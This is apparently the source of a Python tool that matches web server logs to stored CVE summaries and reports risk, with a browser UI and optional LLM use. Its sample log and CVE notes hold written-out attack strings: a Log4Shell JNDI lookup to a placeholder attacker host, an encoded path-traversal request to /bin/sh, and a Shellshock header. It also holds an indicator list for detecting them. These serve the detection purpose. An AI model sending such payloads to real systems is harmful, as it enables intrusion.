from __future__ import annotations

import argparse
import hashlib
import html
import json
import math
import os
import re
import sqlite3
import sys
import time
import urllib.error
import urllib.request
from dataclasses import asdict, dataclass
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any


ROOT = Path(__file__).resolve().parent
DATA_DIR = ROOT / "data"
CVE_DIR = DATA_DIR / "cves"
LOG_DIR = DATA_DIR / "logs"
STATIC_DIR = ROOT / "static"
DB_PATH = ROOT / "security_knowledge.db"
DIMENSIONS = 384
TOKEN_RE = re.compile(r"cgi-bin|/bin/sh|%2e|\\.\\.|[a-z0-9_]+")
META_KEYS = {"cve", "title", "severity", "affected", "recommendation"}
MAX_LOG_BYTES = 512_000

DEFAULT_CVE_FILES = {
    "CVE-2021-44228.md": """CVE: CVE-2021-44228
Title: Apache Log4j JNDI remote code execution
Severity: Critical
Affected: Apache Log4j 2.0-beta9 through 2.15.0
Recommendation: Upgrade Log4j to a fixed version, remove JndiLookup from vulnerable deployments, block outbound LDAP/RMI callbacks, and hunt for jndi payloads in application and access logs.
---
Attackers can trigger remote code execution by causing a vulnerable application to log a crafted string such as ${jndi:ldap://attacker.example/a}. Common evidence includes jndi, ldap, rmi, dns callback URLs, obfuscated lower/upper lookups, user-agent payloads, and unexpected outbound connections from Java services.
""",
    "CVE-2021-41773.md": """CVE: CVE-2021-41773
Title: Apache HTTP Server path traversal and file disclosure
Severity: High
Affected: Apache HTTP Server 2.4.49
Recommendation: Upgrade Apache HTTP Server to 2.4.51 or later, verify directory access controls, disable unsafe CGI exposure, and review access logs for encoded traversal sequences.
---
An attacker can map URLs to files outside the expected document root by using encoded traversal patterns such as /.%2e/.%2e/.%2e/.%2e/. If CGI scripts are enabled, the issue can lead to remote code execution. Evidence often appears as requests to cgi-bin, bin/sh, passwd, and encoded dot-dot traversal paths.
""",
    "CVE-2017-5638.md": """CVE: CVE-2017-5638
Title: Apache Struts Jakarta Multipart parser command execution
Severity: Critical
Affected: Apache Struts 2.3.5 through 2.3.31 and 2.5 through 2.5.10
Recommendation: Upgrade Struts to a fixed release, disable vulnerable multipart parsing where possible, and inspect web logs for malicious Content-Type headers and OGNL expressions.
---
Remote attackers can execute commands through crafted Content-Type headers processed by the Jakarta Multipart parser. Indicators include OGNL syntax, #cmd, ProcessBuilder, redirectErrorStream, and unusual command execution strings in request headers or application error logs.
""",
    "CVE-2022-22965.md": """CVE: CVE-2022-22965
Title: Spring Framework class loader manipulation remote code execution
Severity: Critical
Affected: Spring Framework applications running on JDK 9 or later with vulnerable data binding patterns
Recommendation: Upgrade Spring Framework, deploy vendor mitigations, restrict dangerous binding fields, and review access logs for class.module.classLoader patterns.
---
Spring4Shell style exploitation abuses data binding to manipulate class loader properties. Evidence can include parameters such as class.module.classLoader, pipeline.first.pattern, AccessLogValve, suspicious JSP drops, and unexpected writes under Tomcat web roots.
""",
}

DEFAULT_SAMPLE_LOG = """192.0.2.18 - - [01/Jun/2026:00:12:44 +1000] "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 498 "-" "curl/8.1"
192.0.2.18 - - [01/Jun/2026:00:12:45 +1000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 721 "-" "() { :;}; /bin/bash -c 'id'"
198.51.100.77 - - [01/Jun/2026:00:13:02 +1000] "GET /login HTTP/1.1" 200 2412 "-" "Mozilla/5.0"
203.0.113.9 - - [01/Jun/2026:00:13:38 +1000] "GET /search?q=${jndi:ldap://evil.example/a} HTTP/1.1" 400 312 "-" "Mozilla/5.0"
"""

FALLBACK_INDEX_HTML = """<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Security Log Analyzer</title>
  <style>
    body{margin:0;background:#f4f3ee;color:#202124;font-family:Segoe UI,Arial,sans-serif}
    main{max-width:1180px;margin:0 auto;padding:24px;display:grid;grid-template-columns:1fr 1fr;gap:16px}
    header{max-width:1180px;margin:0 auto;padding:24px 24px 0}
    h1{margin:0 0 6px;font-size:30px}p{color:#666}
    section{background:#fff;border:1px solid #ddd7cc;border-radius:8px;padding:16px;box-shadow:0 18px 40px rgba(40,36,28,.1)}
    textarea{width:100%;height:430px;box-sizing:border-box;background:#151515;color:#f0eadf;border:1px solid #333;border-radius:8px;padding:12px;font-family:Consolas,monospace}
    button{width:100%;height:46px;margin-top:12px;border:0;border-radius:8px;background:#2b8c83;color:#fff;font-weight:800;cursor:pointer}
    pre{white-space:pre-wrap;overflow:auto;height:520px;background:#151515;color:#f0eadf;border-radius:8px;padding:12px}
    .row{display:flex;gap:12px;align-items:center;margin-top:10px}.row input{accent-color:#2b8c83}
    @media(max-width:900px){main{grid-template-columns:1fr}}
  </style>
</head>
<body>
  <header>
    <h1>Security Log Analyzer</h1>
    <p>Fallback UI loaded from app.py. For the full UI, extract the zip and keep the static folder.</p>
  </header>
  <main>
    <section>
      <h2>Log Input</h2>
      <textarea id="logText"></textarea>
      <div class="row">
        <label>Top CVEs <input id="topK" type="number" min="1" max="10" value="4"></label>
        <label><input id="useLlm" type="checkbox"> Use LLM</label>
      </div>
      <button id="analyze">Analyze</button>
    </section>
    <section>
      <h2>Report</h2>
      <pre id="output">Ready.</pre>
    </section>
  </main>
  <script>
    const sample = `192.0.2.18 - - [01/Jun/2026:00:12:44 +1000] "GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 498 "-" "curl/8.1"
192.0.2.18 - - [01/Jun/2026:00:12:45 +1000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 404 721 "-" "() { :;}; /bin/bash -c 'id'"
198.51.100.77 - - [01/Jun/2026:00:13:02 +1000] "GET /login HTTP/1.1" 200 2412 "-" "Mozilla/5.0"
203.0.113.9 - - [01/Jun/2026:00:13:38 +1000] "GET /search?q=${jndi:ldap://evil.example/a} HTTP/1.1" 400 312 "-" "Mozilla/5.0"`;
    document.querySelector("#logText").value = sample;
    document.querySelector("#analyze").addEventListener("click", async () => {
      const output = document.querySelector("#output");
      output.textContent = "Analyzing...";
      try {
        const response = await fetch("/api/analyze", {
          method: "POST",
          headers: {"Content-Type": "application/json"},
          body: JSON.stringify({
            logText: document.querySelector("#logText").value,
            topK: Number(document.querySelector("#topK").value || 4),
            useLlm: document.querySelector("#useLlm").checked
          })
        });
        const data = await response.json();
        output.textContent = response.ok ? data.report : (data.error || "Analysis failed");
      } catch (error) {
        output.textContent = error.message;
      }
    });
  </script>
</body>
</html>"""


@dataclass
class CveDocument:
    cve_id: str
    title: str
    severity: str
    affected: str
    recommendation: str
    source_file: str
    content: str
    embedding: list[float]


@dataclass
class CveMatch:
    cve_id: str
    title: str
    severity: str
    affected: str
    recommendation: str
    source_file: str
    content: str
    vector_score: float
    keyword_score: float
    combined_score: float


@dataclass
class AnalysisResult:
    report: str
    risk: str
    matches: list[CveMatch]
    evidence: list[str]
    line_count: int
    used_llm: bool
    note: str
    generated_at: str


def tokenize(text: str) -> list[str]:
    return TOKEN_RE.findall(text.lower())


def embed(text: str) -> list[float]:
    vector = [0.0] * DIMENSIONS
    for token in tokenize(text):
        digest = hashlib.sha256(token.encode("utf-8")).digest()
        index = int.from_bytes(digest[:4], "big", signed=False) % DIMENSIONS
        sign = 1.0 if digest[4] % 2 == 0 else -1.0
        vector[index] += sign

    norm = math.sqrt(sum(value * value for value in vector))
    if norm == 0:
        return vector
    return [value / norm for value in vector]


def cosine(left: list[float], right: list[float]) -> float:
    return sum(a * b for a, b in zip(left, right))


def keyword_score(query_text: str, document_text: str) -> float:
    query_tokens = {token for token in tokenize(query_text) if len(token) >= 3}
    document_tokens = {token for token in tokenize(document_text) if len(token) >= 3}
    if not query_tokens or not document_tokens:
        return 0.0
    overlap = query_tokens & document_tokens
    return len(overlap) / max(1, min(len(query_tokens), len(document_tokens)))


def parse_cve_file(path: Path) -> CveDocument:
    raw = path.read_text(encoding="utf-8").strip()
    metadata: dict[str, str] = {}
    body_lines: list[str] = []

    for line in raw.splitlines():
        key, sep, value = line.partition(":")
        if sep and key.strip().lower() in META_KEYS:
            metadata[key.strip().lower()] = value.strip()
        elif line.strip() != "---":
            body_lines.append(line)

    cve_id = metadata.get("cve", path.stem)
    content = "\n".join(body_lines).strip()
    searchable_text = " ".join(
        [
            cve_id,
            metadata.get("title", cve_id),
            metadata.get("severity", "Unknown"),
            metadata.get("affected", "Unknown"),
            metadata.get("recommendation", ""),
            content,
        ]
    )
    return CveDocument(
        cve_id=cve_id,
        title=metadata.get("title", cve_id),
        severity=metadata.get("severity", "Unknown"),
        affected=metadata.get("affected", "Unknown"),
        recommendation=metadata.get("recommendation", "Review vendor advisory and patch."),
        source_file=path.name,
        content=content,
        embedding=embed(searchable_text),
    )


def connect() -> sqlite3.Connection:
    connection = sqlite3.connect(DB_PATH)
    connection.row_factory = sqlite3.Row
    return connection


def init_db(connection: sqlite3.Connection) -> None:
    connection.execute(
        """
        CREATE TABLE IF NOT EXISTS cve_docs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            cve_id TEXT NOT NULL,
            title TEXT NOT NULL,
            severity TEXT NOT NULL,
            affected TEXT NOT NULL,
            recommendation TEXT NOT NULL,
            source_file TEXT NOT NULL,
            content TEXT NOT NULL,
            embedding_json TEXT NOT NULL,
            created_at TEXT NOT NULL DEFAULT CURRENT_TIMESTAMP
        )
        """
    )
    connection.execute("CREATE INDEX IF NOT EXISTS cve_docs_cve_idx ON cve_docs (cve_id)")
    connection.commit()


def ensure_sample_files() -> None:
    CVE_DIR.mkdir(parents=True, exist_ok=True)
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    if not any(CVE_DIR.glob("*.md")):
        for filename, content in DEFAULT_CVE_FILES.items():
            (CVE_DIR / filename).write_text(content, encoding="utf-8")
    sample_log = LOG_DIR / "sample_apache_attack.log"
    if not sample_log.exists():
        sample_log.write_text(DEFAULT_SAMPLE_LOG, encoding="utf-8")


def ingest_cves(append: bool = False) -> int:
    ensure_sample_files()
    files = sorted(CVE_DIR.glob("*.md"))
    if not files:
        raise SystemExit(f"No CVE markdown files found in {CVE_DIR}")

    with connect() as connection:
        init_db(connection)
        if not append:
            connection.execute("DELETE FROM cve_docs")

        for path in files:
            document = parse_cve_file(path)
            connection.execute(
                """
                INSERT INTO cve_docs (
                    cve_id, title, severity, affected, recommendation,
                    source_file, content, embedding_json
                )
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    document.cve_id,
                    document.title,
                    document.severity,
                    document.affected,
                    document.recommendation,
                    document.source_file,
                    document.content,
                    json.dumps(document.embedding, separators=(",", ":")),
                ),
            )
        connection.commit()
    return len(files)


def ensure_knowledge_base() -> None:
    with connect() as connection:
        init_db(connection)
        count = connection.execute("SELECT COUNT(*) FROM cve_docs").fetchone()[0]
    if count == 0:
        ingest_cves()


def load_documents() -> list[sqlite3.Row]:
    ensure_knowledge_base()
    with connect() as connection:
        rows = connection.execute(
            """
            SELECT cve_id, title, severity, affected, recommendation,
                   source_file, content, embedding_json
            FROM cve_docs
            ORDER BY id
            """
        ).fetchall()
    return rows


def retrieve_matches(log_text: str, top_k: int = 4) -> list[CveMatch]:
    top_k = max(1, min(10, top_k))
    log_embedding = embed(log_text)
    matches: list[CveMatch] = []

    for row in load_documents():
        document_text = " ".join(
            [
                row["cve_id"],
                row["title"],
                row["severity"],
                row["affected"],
                row["recommendation"],
                row["content"],
            ]
        )
        vector_score = cosine(log_embedding, json.loads(row["embedding_json"]))
        key_score = keyword_score(log_text, document_text)
        combined = (vector_score * 0.75) + (key_score * 0.25)
        matches.append(
            CveMatch(
                cve_id=row["cve_id"],
                title=row["title"],
                severity=row["severity"],
                affected=row["affected"],
                recommendation=row["recommendation"],
                source_file=row["source_file"],
                content=row["content"],
                vector_score=round(vector_score, 4),
                keyword_score=round(key_score, 4),
                combined_score=round(combined, 4),
            )
        )

    matches.sort(key=lambda item: item.combined_score, reverse=True)
    return matches[:top_k]


def suspicious_lines(log_text: str, limit: int = 8) -> list[str]:
    indicators = [
        "jndi",
        "ldap",
        "rmi",
        "${",
        ".%2e",
        "%2e",
        "../",
        "/etc/passwd",
        "class.module",
        "processbuilder",
        "ognl",
        "cgi-bin",
        "/bin/sh",
    ]
    lines: list[str] = []
    for line in log_text.splitlines():
        lower = line.lower()
        if any(indicator in lower for indicator in indicators):
            lines.append(line.strip())
        if len(lines) >= limit:
            break
    return lines


def risk_level(matches: list[CveMatch], evidence: list[str]) -> str:
    if not evidence:
        return "Low" if not matches else "Medium"
    if any(match.severity.lower() == "critical" for match in matches):
        return "Critical"
    if any(match.severity.lower() == "high" for match in matches):
        return "High"
    return "Medium"


def build_prompt(log_text: str, matches: list[CveMatch]) -> str:
    context = []
    for index, match in enumerate(matches, start=1):
        context.append(
            "\n".join(
                [
                    f"Match {index}",
                    f"CVE: {match.cve_id}",
                    f"Title: {match.title}",
                    f"Severity: {match.severity}",
                    f"Affected: {match.affected}",
                    f"Vector score: {match.vector_score}",
                    f"Keyword score: {match.keyword_score}",
                    f"Recommendation: {match.recommendation}",
                    f"Knowledge: {match.content}",
                ]
            )
        )

    return f"""You are a cyber security log analysis assistant. Use only the log text and local CVE context below.

Output concise Markdown with:
1. Overall risk level.
2. Exact evidence lines.
3. Most likely CVE matches and why.
4. Remediation steps.
5. Linux investigation commands.
6. Any uncertainty.

Local CVE context:
{chr(10).join(context)}

Log:
```log
{log_text[:12000]}
```
"""


def call_openai_compatible(prompt: str) -> str:
    api_key = os.getenv("OPENAI_API_KEY", "").strip()
    if not api_key:
        raise RuntimeError("OPENAI_API_KEY is not set")

    base_url = os.getenv("OPENAI_BASE_URL", "https://api.openai.com/v1").rstrip("/")
    model = os.getenv("MODEL_NAME", "gpt-4o-mini")
    payload = {
        "model": model,
        "messages": [
            {"role": "system", "content": "You are a precise cyber security analyst."},
            {"role": "user", "content": prompt},
        ],
        "temperature": 0.2,
    }
    request = urllib.request.Request(
        f"{base_url}/chat/completions",
        data=json.dumps(payload).encode("utf-8"),
        headers={
            "Authorization": f"Bearer {api_key}",
            "Content-Type": "application/json",
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            data = json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as error:
        body = error.read().decode("utf-8", errors="replace")
        raise RuntimeError(f"LLM request failed: HTTP {error.code} {body}") from error
    return data["choices"][0]["message"]["content"]


def local_report(log_text: str, matches: list[CveMatch], evidence: list[str], note: str) -> str:
    risk = risk_level(matches, evidence)
    lines = [
        "# AI Security Log Analysis Report",
        "",
        f"> {note}",
        "",
        "## Overall Risk",
        "",
        f"- Risk: **{risk}**",
        f"- Log lines analyzed: {len(log_text.splitlines())}",
        f"- CVE candidates retrieved: {len(matches)}",
        "",
        "## Evidence",
        "",
    ]

    if evidence:
        lines.extend(f"- `{line.replace('`', chr(39))}`" for line in evidence)
    else:
        lines.append("- No high-confidence attack line was found. Expand the log time range and rerun.")

    lines.extend(["", "## CVE Matches", ""])
    for match in matches:
        lines.extend(
            [
                f"- **{match.cve_id}** - {match.title}",
                f"  Severity: {match.severity}",
                f"  Affected: {match.affected}",
                f"  Scores: vector={match.vector_score}, keyword={match.keyword_score}, combined={match.combined_score}",
                "  Why: the log shares exploit indicators, paths, payload fragments, or product terms with this CVE document.",
            ]
        )

    lines.extend(["", "## Remediation", ""])
    recommendations = []
    for match in matches:
        if match.recommendation not in recommendations:
            recommendations.append(match.recommendation)
    lines.extend(f"- {recommendation}" for recommendation in recommendations)
    lines.append("- Preserve raw access logs, application logs, system journals, and audit logs for incident review.")

    lines.extend(
        [
            "",
            "## Linux Investigation Commands",
            "",
            "```bash",
            "grep -RniE 'jndi|ldap|rmi|\\.%2e|%2e|class\\.module|ProcessBuilder|/bin/sh|cgi-bin' /var/log 2>/dev/null",
            "journalctl --since '24 hours ago' | grep -Ei 'error|exception|jndi|ldap|rce|exploit'",
            "ss -tpn",
            "find /var/www /opt /tmp -type f -mtime -3 -ls 2>/dev/null",
            "ps auxww --sort=-%cpu | head -20",
            "```",
        ]
    )
    return "\n".join(lines)


def analyze(log_text: str, top_k: int = 4, use_llm: bool = False) -> AnalysisResult:
    matches = retrieve_matches(log_text, top_k)
    evidence = suspicious_lines(log_text)
    note = "Local fallback report generated without external services."
    used_llm = False

    if use_llm:
        try:
            report = call_openai_compatible(build_prompt(log_text, matches))
            note = "Report generated through OpenAI-compatible chat completions."
            used_llm = True
        except Exception as exception:
            note = f"LLM unavailable; local fallback used. Reason: {exception}"
            report = local_report(log_text, matches, evidence, note)
    else:
        report = local_report(log_text, matches, evidence, note)

    return AnalysisResult(
        report=report,
        risk=risk_level(matches, evidence),
        matches=matches,
        evidence=evidence,
        line_count=len(log_text.splitlines()),
        used_llm=used_llm,
        note=note,
        generated_at=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    )


class AppHandler(BaseHTTPRequestHandler):
    server_version = "SecurityLogAnalyzerPython/1.0"

    def do_GET(self) -> None:
        if self.path == "/api/health":
            self.write_json(
                HTTPStatus.OK,
                {
                    "status": "ok",
                    "database": str(DB_PATH),
                    "llmAvailable": bool(os.getenv("OPENAI_API_KEY", "").strip()),
                    "modelName": os.getenv("MODEL_NAME", "gpt-4o-mini"),
                },
            )
            return

        path = self.path.split("?", 1)[0]
        if path == "/":
            path = "/index.html"
        safe_path = Path(path.lstrip("/"))
        if ".." in safe_path.parts:
            self.write_text(HTTPStatus.BAD_REQUEST, "Bad request")
            return
        file_path = STATIC_DIR / safe_path
        if not file_path.exists() or not file_path.is_file():
            if path == "/index.html":
                self.write_html(HTTPStatus.OK, FALLBACK_INDEX_HTML)
                return
            self.write_text(HTTPStatus.NOT_FOUND, "Not found")
            return
        self.write_file(file_path)

    def do_POST(self) -> None:
        if self.path != "/api/analyze":
            self.write_text(HTTPStatus.NOT_FOUND, "Not found")
            return

        length = int(self.headers.get("Content-Length", "0"))
        if length > MAX_LOG_BYTES:
            self.write_json(HTTPStatus.REQUEST_ENTITY_TOO_LARGE, {"error": "Log payload is too large."})
            return

        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
            log_text = str(payload.get("logText", "")).strip()
            if not log_text:
                self.write_json(HTTPStatus.BAD_REQUEST, {"error": "logText is required."})
                return
            top_k = int(payload.get("topK", 4))
            use_llm = bool(payload.get("useLlm", False))
            result = analyze(log_text, top_k=top_k, use_llm=use_llm)
            self.write_json(HTTPStatus.OK, result_to_json(result))
        except Exception as exception:
            self.write_json(HTTPStatus.INTERNAL_SERVER_ERROR, {"error": str(exception)})

    def log_message(self, format: str, *args: Any) -> None:
        sys.stderr.write("%s - %s\n" % (self.address_string(), format % args))

    def write_json(self, status: HTTPStatus, payload: Any) -> None:
        data = json.dumps(payload, ensure_ascii=True).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def write_text(self, status: HTTPStatus, value: str) -> None:
        data = value.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def write_html(self, status: HTTPStatus, value: str) -> None:
        data = value.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def write_file(self, path: Path) -> None:
        content_types = {
            ".html": "text/html; charset=utf-8",
            ".css": "text/css; charset=utf-8",
            ".js": "application/javascript; charset=utf-8",
        }
        data = path.read_bytes()
        self.send_response(HTTPStatus.OK)
        self.send_header("Content-Type", content_types.get(path.suffix, "application/octet-stream"))
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


def result_to_json(result: AnalysisResult) -> dict[str, Any]:
    payload = asdict(result)
    payload["matches"] = [asdict(match) for match in result.matches]
    return payload


def serve(port: int) -> None:
    ensure_knowledge_base()
    server = ThreadingHTTPServer(("127.0.0.1", port), AppHandler)
    print(f"Python Security Log Analyzer UI running at http://127.0.0.1:{port}")
    server.serve_forever()


def main() -> None:
    parser = argparse.ArgumentParser(description="Pure Python AI security log analyzer.")
    subparsers = parser.add_subparsers(dest="command")

    init_parser = subparsers.add_parser("init", help="Ingest CVE markdown files into SQLite.")
    init_parser.add_argument("--append", action="store_true", help="Append instead of replacing existing rows.")

    analyze_parser = subparsers.add_parser("analyze", help="Analyze a log file from the CLI.")
    analyze_parser.add_argument("--log", type=Path, default=LOG_DIR / "sample_apache_attack.log")
    analyze_parser.add_argument("--top-k", type=int, default=4)
    analyze_parser.add_argument("--use-llm", action="store_true")

    serve_parser = subparsers.add_parser("serve", help="Start the browser UI.")
    serve_parser.add_argument("--port", type=int, default=8090)

    args = parser.parse_args()
    if args.command is None:
        print("No command provided; starting the browser UI on http://127.0.0.1:8090")
        print("Press Ctrl+C to stop the server.")
        serve(8090)
    elif args.command == "init":
        count = ingest_cves(append=args.append)
        print(f"Ingested {count} CVE documents into {DB_PATH}.")
    elif args.command == "analyze":
        log_text = args.log.read_text(encoding="utf-8")
        result = analyze(log_text, top_k=args.top_k, use_llm=args.use_llm)
        print(result.report)
    elif args.command == "serve":
        serve(args.port)


if __name__ == "__main__":
    main()
